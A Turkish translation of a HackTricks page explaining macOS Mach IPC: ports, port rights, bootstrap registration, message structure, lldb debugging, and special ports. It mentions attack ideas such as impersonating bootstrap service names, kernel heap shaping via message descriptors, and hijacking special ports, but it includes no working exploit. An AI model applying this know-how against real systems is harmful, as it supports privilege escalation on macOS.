# <span class="translation-source-anchor" id="macos-ipc---inter-process-communication"></span>macOS IPC – Süreçler Arası İletişim

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="portlar-üzerinden-mach-messaging"></span><span class="translation-source-anchor" id="mach-messaging-via-ports"></span>Portlar aracılığıyla Mach mesajlaşması

### <span class="translation-source-anchor" id="basic-information"></span>Temel Bilgiler

Mach, kaynakları paylaşmak için **görevleri** **en küçük birim** olarak kullanır ve her görev **birden çok iş parçacığı** içerebilir. Bu **görevler ve iş parçacıkları, POSIX süreçleri ve iş parçacıklarıyla 1:1 eşleştirilir**.

Görevler arasındaki iletişim, tek yönlü iletişim kanallarını kullanan Mach Süreçler Arası İletişim (IPC) aracılığıyla gerçekleşir. **Mesajlar portlar arasında aktarılır**; portlar, çekirdek tarafından yönetilen bir tür **mesaj kuyruğu** işlevi görür.

Bir **port** , Mach IPC'nin **temel** öğesidir. **Mesaj göndermek ve almak** için kullanılabilir.

Her sürecin bir **IPC tablosu** vardır; bu tabloda **sürecin Mach portları** bulunur. Bir Mach portunun adı aslında bir sayıdır (çekirdek nesnesine işaret eden bir gösterici).

Bir süreç, bazı haklarla birlikte bir port adını **başka bir göreve** de gönderebilir; çekirdek bu kaydı **diğer görevin IPC tablosunda** görünür hâle getirir.

### <span class="translation-source-anchor" id="port-rights"></span>Port Hakları

Bir görevin hangi işlemleri yapabileceğini belirleyen port hakları, bu iletişim için kritik öneme sahiptir. Olası **port hakları** şunlardır ([tanımların kaynağı](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)):<sup>[[1]](#references)</sup>

- **Alma hakkı**, porta gönderilen mesajların alınmasını sağlar. Mach portları MPSC (çoklu üretici, tek tüketici) kuyruklarıdır; yani tüm sistemde her port için yalnızca **tek bir alma hakkı** bulunabilir (birden çok sürecin aynı borunun okuma ucuna ait dosya tanımlayıcılarını tutabildiği borulardan farklı olarak).
  - **Alma hakkına sahip bir görev** mesaj alabilir ve **Gönderme hakları oluşturabilir**; böylece mesaj gönderebilir. Başlangıçta yalnızca **sahip görev kendi portu üzerinde Alma hakkına sahiptir**.
  - Alma hakkının sahibi **ölürse** ya da onu sonlandırırsa **gönderme hakkı işe yaramaz hâle gelir (ölü ad)**.
- **Gönderme hakkı**, porta mesaj gönderilmesini sağlar.
  - Gönderme hakkı **kopyalanabilir** ; böylece Gönderme hakkına sahip bir görev bu hakkı kopyalayıp **üçüncü bir göreve verebilir**.
  - **Port haklarının** Mac mesajları aracılığıyla da **aktarılabileceğini** unutmayın.
- **Tek seferlik gönderme hakkı**, porta tek bir mesaj gönderilmesini sağlar ve ardından ortadan kalkar.
  - Bu hakkın **kopyalanması** **mümkün değildir** , ancak **taşınabilir**.
- **Port kümesi hakkı**, tek bir port yerine bir _port kümesini_ belirtir. Bir port kümesinden mesaj alınırken, kümedeki portlardan birindeki mesaj kuyruktan çıkarılır. Port kümeleri, Unix'teki `select`/`poll`/`epoll`/`kqueue` gibi, aynı anda birden çok portu dinlemek için kullanılabilir.
- **Ölü ad**, gerçek bir port hakkı değil, yalnızca bir yer tutucudur. Bir port yok edildiğinde, o porta ait mevcut tüm port hakları ölü ada dönüşür.

**Görevler, SEND haklarını başkalarına aktarabilir** ve böylece onların da yanıt olarak mesaj göndermesini sağlayabilir. **SEND hakları da kopyalanabilir; böylece bir görev hakkı çoğaltıp üçüncü bir göreve verebilir**. Bu durum, **bootstrap sunucusu** olarak bilinen bir aracı süreçle birleştiğinde görevler arasında etkili iletişim kurulmasını sağlar.

### <span class="translation-source-anchor" id="file-portları"></span><span class="translation-source-anchor" id="file-ports"></span>Dosya Portları

Dosya portları, dosya tanımlayıcılarının Mach portları içinde kapsüllenmesini sağlar (Mach port hakları kullanılarak). Belirli bir dosya tanımlayıcısından `fileport` oluşturmak için `fileport_makeport`, bir `fileport`'tan dosya tanımlayıcısı oluşturmak içinse `fileport_makefd` kullanılabilir.

### <span class="translation-source-anchor" id="establishing-a-communication"></span>İletişim kurma

Daha önce belirtildiği gibi, Mach mesajları kullanarak hak göndermek mümkündür; ancak bir Mach mesajı göndermek için önceden bir hak sahibi olmadan **hak gönderemezsiniz** . Peki ilk iletişim nasıl kurulur?

Bunun için **bootstrap sunucusu** (Mac'te **launchd** ) devreye girer. **Herkes bootstrap sunucusuna bir SEND hakkı alabilir**; bu sayede başka bir sürece mesaj gönderme hakkı istemek mümkündür:

1. **A** görevi **yeni bir port** oluşturur ve bu port için **RECEIVE hakkını** alır.
2. RECEIVE hakkının sahibi olan **A** görevi, **port için bir SEND hakkı oluşturur**.
3. **A** görevi **bootstrap sunucusuyla** bir **bağlantı** kurar ve başlangıçta oluşturduğu porta ait **SEND hakkını ona gönderir** .
   - Herkesin bootstrap sunucusuna bir SEND hakkı alabileceğini unutmayın.
4. A görevi, `bootstrap_register` mesajıyla bootstrap sunucusuna başvurarak **verilen portu bir adla ilişkilendirir** ; örneğin `com.apple.taska`
5. **B** görevi, hizmet adı için bootstrap **arama** işlemini gerçekleştirmek üzere **bootstrap sunucusuyla** etkileşime geçer (`bootstrap_lookup`). Bootstrap sunucusunun yanıt verebilmesi için B görevi, arama mesajının içinde ona **daha önce oluşturduğu bir porta ait SEND hakkını** gönderir. Arama başarılı olursa, **sunucu A görevinden aldığı SEND hakkını çoğaltır** ve **B görevine iletir**.
   - Herkesin bootstrap sunucusuna bir SEND hakkı alabileceğini unutmayın.
6. Bu SEND hakkı sayesinde **Görev B** , **Görev A'ya** bir **mesaj** **gönderme** yeteneğine sahiptir.
7. Çift yönlü iletişimde genellikle **B** görevi, **RECEIVE** hakkına ve **SEND** hakkına sahip yeni bir port oluşturur ve **SEND hakkını A Görevine** verir; böylece B GÖREVİNE mesaj gönderebilir (çift yönlü iletişim).

Önyükleme sunucusu, bir görevin öne sürdüğü hizmet adının doğruluğunu **doğrulayamaz** . Bu, bir **görevin** potansiyel olarak **herhangi bir sistem görevinin kimliğine bürünebileceği**, örneğin yanlış biçimde **bir yetkilendirme hizmetinin adını öne sürüp** ardından her isteği onaylayabileceği anlamına gelir.

Daha sonra Apple, **sistem tarafından sağlanan hizmetlerin adlarını** **SIP korumalı** dizinlerde bulunan güvenli yapılandırma dosyalarında saklar: `/System/Library/LaunchDaemons` ve `/System/Library/LaunchAgents`. Her hizmet adının yanında, **ilişkili ikili dosya da saklanır**. Önyükleme sunucusu, bu hizmet adlarının her biri için bir **RECEIVE hakkı oluşturup elinde tutar**.

Bu önceden tanımlanmış hizmetlerde **arama işlemi biraz farklıdır**. Bir hizmet adı aranırken launchd hizmeti dinamik olarak başlatır. Yeni iş akışı şöyledir:

- **B** görevi bir hizmet adı için önyükleme **arama** işlemi başlatır.
- **launchd** görevin çalışıp çalışmadığını kontrol eder ve çalışmıyorsa **başlatır** .
- **A** görevi (hizmet), bir **başlangıç yoklaması** gerçekleştirir (`bootstrap_check_in()`). Burada **bootstrap** sunucusu bir SEND hakkı oluşturup elinde tutar ve **RECEIVE hakkını A görevine aktarır**.
- launchd, **SEND hakkını çoğaltır ve B Görevine gönderir**.
- **B** görevi, **RECEIVE** hakkına ve **SEND** hakkına sahip yeni bir port oluşturur ve **SEND hakkını Görev A'ya** (svc) vererek TASK B'ye mesaj gönderebilmesini sağlar (çift yönlü iletişim).

Ancak bu süreç yalnızca önceden tanımlanmış sistem görevleri için geçerlidir. Sistem dışı görevler, daha önce açıklandığı şekilde çalışmaya devam eder; bu da kimliğe bürünmeye olanak tanıyabilir.

> [!CAUTION]
> Dolayısıyla launchd hiçbir zaman çökmemelidir; aksi takdirde tüm sistem çöker.

### <span class="translation-source-anchor" id="a-mach-message"></span>Bir Mach Mesajı

[Daha fazla bilgiye buradan ulaşın](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)<sup>[[4]](#references)</sup>

Temelde bir sistem çağrısı olan `mach_msg` işlevi, Mach mesajlarını göndermek ve almak için kullanılır. İşlevin ilk bağımsız değişkeni olarak gönderilecek mesajı alması gerekir. Bu mesaj, ardından gerçek mesaj içeriğinin geldiği bir `mach_msg_header_t` yapısıyla başlamalıdır. Yapı şu şekilde tanımlanır:

```c
typedef struct {
	mach_msg_bits_t               msgh_bits;
	mach_msg_size_t               msgh_size;
	mach_port_t                   msgh_remote_port;
	mach_port_t                   msgh_local_port;
	mach_port_name_t              msgh_voucher_port;
	mach_msg_id_t                 msgh_id;
} mach_msg_header_t;
```

_**alma hakkına**_ sahip süreçler, bir Mach portunda mesaj alabilir. Buna karşılık, **gönderenlere** bir _**gönderme**_ veya _**tek seferlik gönderme hakkı**_ verilir. Tek seferlik gönderme hakkı yalnızca tek bir mesaj göndermek içindir; mesaj gönderildikten sonra geçersiz hâle gelir.<sup>[[11]](#references)</sup>

İlk alan olan **`msgh_bits`** bir bit eşlemidir:

- İlk bit (en anlamlı bit), mesajın karmaşık olduğunu belirtmek için kullanılır (aşağıda daha fazla bilgi verilecektir).
- 3\. ve 4. bitler çekirdek tarafından kullanılır.
- İkinci baytın **en az anlamlı 5 biti** , **kupon** için kullanılabilir: anahtar/değer çiftleri göndermeye yarayan başka bir port türü.
- Üçüncü baytın **en az anlamlı 5 biti** , **yerel port** için kullanılabilir.
- Dördüncü baytın **en az anlamlı 5 biti** , **uzak port** için kullanılabilir.

Kuponda, yerel ve uzak portlarda belirtilebilecek türler şunlardır ([**mach/message.h**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html) dosyasından):<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_TYPE_MOVE_RECEIVE      16      /* Must hold receive right */
#define MACH_MSG_TYPE_MOVE_SEND         17      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MOVE_SEND_ONCE    18      /* Must hold sendonce right */
#define MACH_MSG_TYPE_COPY_SEND         19      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MAKE_SEND         20      /* Must hold receive right */
#define MACH_MSG_TYPE_MAKE_SEND_ONCE    21      /* Must hold receive right */
#define MACH_MSG_TYPE_COPY_RECEIVE      22      /* NOT VALID */
#define MACH_MSG_TYPE_DISPOSE_RECEIVE   24      /* must hold receive right */
#define MACH_MSG_TYPE_DISPOSE_SEND      25      /* must hold send right(s) */
#define MACH_MSG_TYPE_DISPOSE_SEND_ONCE 26      /* must hold sendonce right */
```

Örneğin, `MACH_MSG_TYPE_MAKE_SEND_ONCE`, bu port için bir **tek seferlik gönderme** **hakkının** türetilip aktarılması gerektiğini **belirtmek** için kullanılabilir. Alıcının yanıt verebilmesini önlemek için `MACH_PORT_NULL` da belirtilebilir.

Kolay bir **çift yönlü iletişim** sağlamak için bir süreç, Mach **mesaj başlığında** _yanıt portu_ olarak adlandırılan bir **Mach portu** (**`msgh_local_port`**) belirtebilir; burada mesajın **alıcı** mesaja **yanıt gönderebilir** .

> [!TIP]
> Bu tür çift yönlü iletişimin, yanıt bekleyen XPC mesajlarında (`xpc_connection_send_message_with_reply` ve `xpc_connection_send_message_with_reply_sync`) kullanıldığını unutmayın. Ancak çift yönlü iletişimi oluşturmak için, daha önce açıklandığı gibi **genellikle farklı portlar oluşturulur** .

Mesaj başlığındaki diğer alanlar şunlardır:

- `msgh_size`: paketin tamamının boyutu.
- `msgh_remote_port`: mesajın gönderildiği port.
- `msgh_voucher_port`: [Mach kuponları](https://robert.sesek.com/2023/6/mach_vouchers.html).
- `msgh_id`: bu iletinin alıcı tarafından yorumlanan kimliği.

> [!CAUTION]
> Unutmayın, **mach iletileri, mach çekirdeğinde yerleşik, `mach port` üzerinden** gönderilir. Bu, **tek alıcılı**, **çok göndericili** bir iletişim kanalıdır. **Birden fazla süreç** , bir mach portuna **ileti gönderebilir** , ancak herhangi bir anda yalnızca **tek bir süreç bu porttan ileti okuyabilir** .

İletiler önce **`mach_msg_header_t`** başlığından, ardından **gövde** ve (varsa) **fragmandan** oluşur; ayrıca yanıt verme izni sağlayabilirler. Bu durumlarda çekirdeğin yalnızca iletiyi bir görevden diğerine aktarması yeterlidir.

**Fragman** , **çekirdek tarafından iletiye eklenen bilgidir** (kullanıcı tarafından ayarlanamaz) ve ileti alımı sırasında `MACH_RCV_TRAILER_<trailer_opt>` bayraklarıyla istenebilir (istenebilecek farklı bilgiler vardır).

#### <span class="translation-source-anchor" id="complex-messages"></span>Karmaşık İletiler

Ancak, ek port haklarını aktaran veya belleği paylaşan iletiler gibi daha **karmaşık** iletiler de vardır; bu durumlarda çekirdeğin bu nesneleri alıcıya göndermesi gerekir. Bu durumlarda başlığın en anlamlı biti olan `msgh_bits` ayarlanır.

Aktarılabilecek tanımlayıcılar [**`mach/message.h`**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html) içinde tanımlanmıştır:<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_PORT_DESCRIPTOR                0
#define MACH_MSG_OOL_DESCRIPTOR                 1
#define MACH_MSG_OOL_PORTS_DESCRIPTOR           2
#define MACH_MSG_OOL_VOLATILE_DESCRIPTOR        3
#define MACH_MSG_GUARDED_PORT_DESCRIPTOR        4

#pragma pack(push, 4)

typedef struct{
	natural_t                     pad1;
	mach_msg_size_t               pad2;
	unsigned int                  pad3 : 24;
	mach_msg_descriptor_type_t    type : 8;
} mach_msg_type_descriptor_t;
```

32 bitte tüm tanımlayıcılar 12 B'dir ve tanımlayıcı türü 11. bayttadır. 64 bitte boyutlar değişiklik gösterir.

> [!CAUTION]
> Çekirdek, tanımlayıcıları bir görevden diğerine kopyalar; ancak önce **çekirdek belleğinde bir kopya oluşturur**. "Feng Shui" olarak bilinen bu teknik, bir sürecin kendisine tanımlayıcı göndermesini sağlayarak **çekirdeğin verileri kendi belleğine kopyalamasını** sağlamak için çeşitli açıklardan yararlanma saldırılarında kötüye kullanılmıştır. Ardından süreç iletileri alabilir (çekirdek bunları serbest bırakır).
>
> **Güvenlik açığı bulunan bir sürece port hakları göndermek** de mümkündür; bu haklar, süreç bunları işlemese bile süreçte görünür.

### <span class="translation-source-anchor" id="mac-ports-apis"></span>Mac Port API'leri

Portların görev ad alanıyla ilişkili olduğunu unutmayın. Bu nedenle bir port oluşturmak veya aramak için görev ad alanı da sorgulanır (daha fazla bilgi için `mach/mach_port.h`):<sup>[[6]](#references)</sup>

- **`mach_port_allocate` | `mach_port_construct`**: Bir port **oluşturur** .
  - `mach_port_allocate` bir **port kümesi** de oluşturabilir: bir grup port üzerinde alma hakkı. Bir ileti alındığında, hangi porttan geldiği belirtilir.
- `mach_port_allocate_name`: Portun adını değiştirir (varsayılan olarak 32 bitlik bir tamsayıdır).
- `mach_port_names`: Hedefin port adlarını alır.
- `mach_port_type`: Bir görevin bir ad üzerindeki haklarını alır.
- `mach_port_rename`: Bir portu yeniden adlandırır (FD'ler için dup2 gibi).
- `mach_port_allocate`: Yeni bir RECEIVE, PORT_SET veya DEAD_NAME ayırır.
- `mach_port_insert_right`: RECEIVE hakkına sahip olduğunuz bir portta yeni bir hak oluşturur.
- `mach_port_...`
- **`mach_msg`** | **`mach_msg_overwrite`**: **mach iletilerini göndermek ve almak** için kullanılan işlevlerdir. Overwrite sürümü, ileti alımı için farklı bir arabellek belirtmeye olanak tanır (diğer sürüm mevcut arabelleği yeniden kullanır).

### <span class="translation-source-anchor" id="debug-mach_msg"></span>mach_msg hatalarını ayıklama

**`mach_msg`** ve **`mach_msg_overwrite`** işlevleri mesaj gönderip almak için kullanıldığından, bu işlevlere kesme noktası koymak gönderilen ve alınan mesajları incelemeyi sağlar.

Örneğin, hata ayıklayabildiğiniz herhangi bir uygulamada hata ayıklamayı başlatın; uygulama, bu işlevi kullanacak olan **`libSystem.B` kitaplığını yükler**.

<pre class="language-armasm"><code class="lang-armasm"><strong>(lldb) b mach_msg
</strong>Breakpoint 1: where = libsystem_kernel.dylib`mach_msg, address = 0x00000001803f6c20
<strong>(lldb) r
</strong>Process 71019 launched: '/Users/carlospolop/Desktop/sandboxedapp/SandboxedShellAppDown.app/Contents/MacOS/SandboxedShellApp' (arm64)
Process 71019 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
libsystem_kernel.dylib`mach_msg:
->  0x181d3ac20 <+0>:  pacibsp
    0x181d3ac24 <+4>:  sub    sp, sp, #0x20
    0x181d3ac28 <+8>:  stp    x29, x30, [sp, #0x10]
    0x181d3ac2c <+12>: add    x29, sp, #0x10
Target 0: (SandboxedShellApp) stopped.
<strong>(lldb) bt
</strong>* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
    frame #1: 0x0000000181ac3454 libxpc.dylib`_xpc_pipe_mach_msg + 56
    frame #2: 0x0000000181ac2c8c libxpc.dylib`_xpc_pipe_routine + 388
    frame #3: 0x0000000181a9a710 libxpc.dylib`_xpc_interface_routine + 208
    frame #4: 0x0000000181abbe24 libxpc.dylib`_xpc_init_pid_domain + 348
    frame #5: 0x0000000181abb398 libxpc.dylib`_xpc_uncork_pid_domain_locked + 76
    frame #6: 0x0000000181abbbfc libxpc.dylib`_xpc_early_init + 92
    frame #7: 0x0000000181a9583c libxpc.dylib`_libxpc_initializer + 1104
    frame #8: 0x000000018e59e6ac libSystem.B.dylib`libSystem_initializer + 236
    frame #9: 0x0000000181a1d5c8 dyld`invocation function for block in dyld4::Loader::findAndRunAllInitializers(dyld4::RuntimeState&) const::$_0::operator()() const + 168
</code></pre>

**`mach_msg`** işlevinin bağımsız değişkenlerini görmek için yazmaçları kontrol edin. Bunlar ([mach/message.h](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html) dosyasındaki) bağımsız değişkenlerdir:

```c
__WATCHOS_PROHIBITED __TVOS_PROHIBITED
extern mach_msg_return_t        mach_msg(
	mach_msg_header_t *msg,
	mach_msg_option_t option,
	mach_msg_size_t send_size,
	mach_msg_size_t rcv_size,
	mach_port_name_t rcv_name,
	mach_msg_timeout_t timeout,
	mach_port_name_t notify);
```

Değerleri yazmaçlardan alın:

```armasm
reg read $x0 $x1 $x2 $x3 $x4 $x5 $x6
      x0 = 0x0000000124e04ce8 ;mach_msg_header_t (*msg)
      x1 = 0x0000000003114207 ;mach_msg_option_t (option)
      x2 = 0x0000000000000388 ;mach_msg_size_t (send_size)
      x3 = 0x0000000000000388 ;mach_msg_size_t (rcv_size)
      x4 = 0x0000000000001f03 ;mach_port_name_t (rcv_name)
      x5 = 0x0000000000000000 ;mach_msg_timeout_t (timeout)
      x6 = 0x0000000000000000 ;mach_port_name_t (notify)
```

İlk bağımsız değişkeni kontrol ederek ileti başlığını inceleyin:

```armasm
(lldb) x/6w $x0
0x124e04ce8: 0x00131513 0x00000388 0x00000807 0x00001f03
0x124e04cf8: 0x00000b07 0x40000322

; 0x00131513 -> mach_msg_bits_t (msgh_bits) = 0x13 (MACH_MSG_TYPE_COPY_SEND) in local | 0x1500 (MACH_MSG_TYPE_MAKE_SEND_ONCE) in remote | 0x130000 (MACH_MSG_TYPE_COPY_SEND) in voucher
; 0x00000388 -> mach_msg_size_t (msgh_size)
; 0x00000807 -> mach_port_t (msgh_remote_port)
; 0x00001f03 -> mach_port_t (msgh_local_port)
; 0x00000b07 -> mach_port_name_t (msgh_voucher_port)
; 0x40000322 -> mach_msg_id_t (msgh_id)
```

Bu `mach_msg_bits_t` türü, yanıt verilmesini sağlamak için çok yaygındır.

### <span class="translation-source-anchor" id="portları-numaralandırma"></span><span class="translation-source-anchor" id="enumerate-ports"></span>Bağlantı noktalarını listeleme

```bash
lsmp -p <pid>

sudo lsmp -p 1
Process (1) : launchd
  name      ipc-object    rights     flags   boost  reqs  recv  send sonce oref  qlimit  msgcount  context            identifier  type
---------   ----------  ----------  -------- -----  ---- ----- ----- ----- ----  ------  --------  ------------------ ----------- ------------
0x00000203  0x181c4e1d  send        --------        ---            2                                                  0x00000000  TASK-CONTROL SELF (1) launchd
0x00000303  0x183f1f8d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x00000403  0x183eb9dd  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000051b  0x1840cf3d  send        --------        ---            2        ->        6         0  0x0000000000000000 0x00011817  (380) WindowServer
0x00000603  0x183f698d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000070b  0x175915fd  recv,send   ---GS---     0  ---      1     2         Y        5         0  0x0000000000000000
0x00000803  0x1758794d  send        --------        ---            1                                                  0x00000000  CLOCK
0x0000091b  0x192c71fd  send        --------        D--            1        ->        1         0  0x0000000000000000 0x00028da7  (418) runningboardd
0x00000a6b  0x1d4a18cd  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00006a03  (92247) Dock
0x00000b03  0x175a5d4d  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00001803  (310) logd
[...]
0x000016a7  0x192c743d  recv,send   --TGSI--     0  ---      1     1         Y       16         0  0x0000000000000000
                  +     send        --------        ---            1         <-                                       0x00002d03  (81948) seserviced
                  +     send        --------        ---            1         <-                                       0x00002603  (74295) passd
                  [...]
```

**name** , bağlantı noktasına verilen varsayılan addır (ilk 3 baytta nasıl **arttığına** bakın). **`ipc-object`** , bağlantı noktasının **karma hâle getirilmiş** benzersiz **tanımlayıcısıdır** .\
Yalnızca **`send`** iznine sahip bağlantı noktalarının, bağlantı noktasının **sahibini tanımladığına** da dikkat edin (bağlantı noktası adı + pid).\
Ayrıca, **`+`** işaretinin **aynı bağlantı noktasına bağlı diğer görevleri** belirtmek için kullanıldığına dikkat edin.

Ayrıca, kayıtlı **hizmet adlarını** görmek için [**procesxp**](https://www.newosxbook.com/tools/procexp.html) kullanmak da mümkündür (`com.apple.system-task-port` gerektiğinden SIP devre dışı bırakılmış olmalıdır):

```
procesp 1 ports
```

Bu aracı iOS'a [http://newosxbook.com/tools/binpack64-256.tar.gz](http://newosxbook.com/tools/binpack64-256.tar.gz) adresinden indirerek yükleyebilirsiniz.

### <span class="translation-source-anchor" id="code-example"></span>Kod örneği

Şuna dikkat edin: **gönderenin** bir bağlantı noktası **ayırdığına** , `org.darlinghq.example` adı için bir **gönderme hakkı** oluşturup bunu **önyükleme sunucusuna** gönderdiğine; gönderenin ise bu adın **gönderme hakkını** istediğine ve bunu kullandığına ileti **göndermek** için kullandı.<sup>[[1]](#references)</sup>

{{#tabs}}
{{#tab name="receiver.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc receiver.c -o receiver

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Create a new port.
    mach_port_t port;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &port);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_allocate() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_allocate() created port right name %d\n", port);


    // Give us a send right to this port, in addition to the receive right.
    kr = mach_port_insert_right(mach_task_self(), port, port, MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_insert_right() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_insert_right() inserted a send right\n");


    // Send the send right to the bootstrap server, so that it can be looked up by other processes.
    kr = bootstrap_register(bootstrap_port, "org.darlinghq.example", port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_register() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_register()'ed our port\n");


    // Wait for a message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
        mach_msg_trailer_t trailer;
    } message;

    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_RCV_MSG,     // Options. We're receiving a message.
        0,                // Size of the message being sent, if sending.
        sizeof(message),  // Size of the buffer for receiving.
        port,             // The port to receive a message on.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Got a message\n");

    message.some_text[9] = 0;
    printf("Text: %s, number: %d\n", message.some_text, message.some_number);
}
```

{{#endtab}}

{{#tab name="sender.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc sender.c -o sender

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Lookup the receiver port using the bootstrap server.
    mach_port_t port;
    kern_return_t kr = bootstrap_look_up(bootstrap_port, "org.darlinghq.example", &port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_look_up() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_look_up() returned port right name %d\n", port);


    // Construct our message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
    } message;

    message.header.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    message.header.msgh_remote_port = port;
    message.header.msgh_local_port = MACH_PORT_NULL;

    strncpy(message.some_text, "Hello", sizeof(message.some_text));
    message.some_number = 35;

    // Send the message.
    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_SEND_MSG,    // Options. We're sending a message.
        sizeof(message),  // Size of the message being sent.
        0,                // Size of the buffer for receiving.
        MACH_PORT_NULL,   // A port to receive a message on, if receiving.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Sent a message\n");
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="ayrıcalıklı-portlar"></span><span class="translation-source-anchor" id="privileged-ports"></span>Ayrıcalıklı Bağlantı Noktaları

Bazı özel bağlantı noktaları, bir görev bu bağlantı noktalarında **SEND** haklarına sahip olduğunda **belirli hassas işlemleri gerçekleştirmesine veya belirli hassas verilere erişmesine** olanak tanır. Hem sundukları yetenekler hem de **SEND haklarının görevler arasında paylaşılabilmesi** nedeniyle bu bağlantı noktaları saldırganlar açısından ilgi çekicidir.

### <span class="translation-source-anchor" id="host-special-ports"></span>Ana Bilgisayar Özel Bağlantı Noktaları

Bu bağlantı noktaları bir sayıyla temsil edilir.

**SEND** hakları **`host_get_special_port`** çağrısıyla, **RECEIVE** hakları ise **`host_set_special_port`** çağrısıyla elde edilebilir. Ancak her iki çağrı da yalnızca kök kullanıcının erişebildiği **`host_priv`** bağlantı noktasını gerektirir. Ayrıca geçmişte kök kullanıcı **`host_set_special_port`** çağrısını yaparak rastgele bağlantı noktalarını ele geçirebiliyordu; örneğin `HOST_KEXTD_PORT` bağlantı noktasını ele geçirerek kod imzalarını atlayabiliyordu (SIP artık bunu engelliyor).

Bunlar 2 gruba ayrılır: **İlk 7 bağlantı noktası çekirdek tarafından sahiplenilir** ; bunlar 1 `HOST_PORT`, 2 `HOST_PRIV_PORT`, 3 `HOST_IO_MASTER_PORT` ve 7 `HOST_MAX_SPECIAL_KERNEL_PORT` değeridir.\
**8** numarasından **itibaren** olanlar **sistem arka plan süreçleri tarafından sahiplenilir** ve şu dosyada tanımlanmış olarak bulunabilir: [**`host_special_ports.h`**](https://opensource.apple.com/source/xnu/xnu-4570.1.46/osfmk/mach/host_special_ports.h.auto.html).

- **Host bağlantı noktası**: Bir süreç bu bağlantı noktası üzerinde **SEND** yetkisine sahipse, aşağıdaki yordamları çağırarak çağıran **sistem** hakkında **bilgi** edinebilir:
  - `host_processor_info`: İşlemci bilgilerini alır
  - `host_info`: Ana makine bilgilerini alır
  - `host_virtual_physical_table_info`: Sanal/Fiziksel sayfa tablosu (MACH_VMDEBUG gerektirir)
  - `host_statistics`: Ana makine istatistiklerini alır
  - `mach_memory_info`: Çekirdek bellek yerleşimini alır
- **Host Priv bağlantı noktası**: Bu bağlantı noktası üzerinde **SEND** hakkına sahip bir süreç, önyükleme verilerini görüntüleme veya bir çekirdek uzantısı yüklemeyi deneme gibi **ayrıcalıklı işlemler** gerçekleştirebilir. Bu izni almak için **sürecin root olması gerekir** .
  - Ayrıca, **`kext_request`** API'sini çağırmak için yalnızca Apple ikili dosyalarına verilen başka yetkilere (**`com.apple.private.kext*`** ) sahip olmak gerekir.
  - Çağrılabilecek diğer yordamlar:
    - `host_get_boot_info`: Get `machine_boot_info()`
    - `host_priv_statistics`: Ayrıcalıklı istatistikleri alır
    - `vm_allocate_cpm`: Bitişik fiziksel bellek ayırır
    - `host_processors`: Ana makine işlemcilerine gönderme hakkı
    - `mach_vm_wire`: Belleği bellekte tutar
  - **root** bu izne erişebildiğinden, **ana makinenin özel veya istisna bağlantı noktalarını ele geçirmek** için `host_set_[special/exception]_port[s]` çağrısını yapabilir.

Şu komutu çalıştırarak **ana makinenin tüm özel bağlantı noktalarını görmek** mümkündür:

```bash
procexp all ports | grep "HSP"
```

### <span class="translation-source-anchor" id="task-özel-portları"></span><span class="translation-source-anchor" id="task-special-ports"></span>Görev Özel Bağlantı Noktaları

Bunlar, iyi bilinen hizmetler için ayrılmış bağlantı noktalarıdır. `task_[get/set]_special_port` çağrısıyla bunları almak/ayarlamak mümkündür. Bunlar `task_special_ports.h` dosyasında bulunabilir:

```c
typedef	int	task_special_port_t;

#define TASK_KERNEL_PORT	1	/* Represents task to the outside
					   world.*/
#define TASK_HOST_PORT		2	/* The host (priv) port for task.  */
#define TASK_BOOTSTRAP_PORT	4	/* Bootstrap environment for task. */
#define TASK_WIRED_LEDGER_PORT	5	/* Wired resource ledger for task. */
#define TASK_PAGED_LEDGER_PORT	6	/* Paged resource ledger for task. */
```

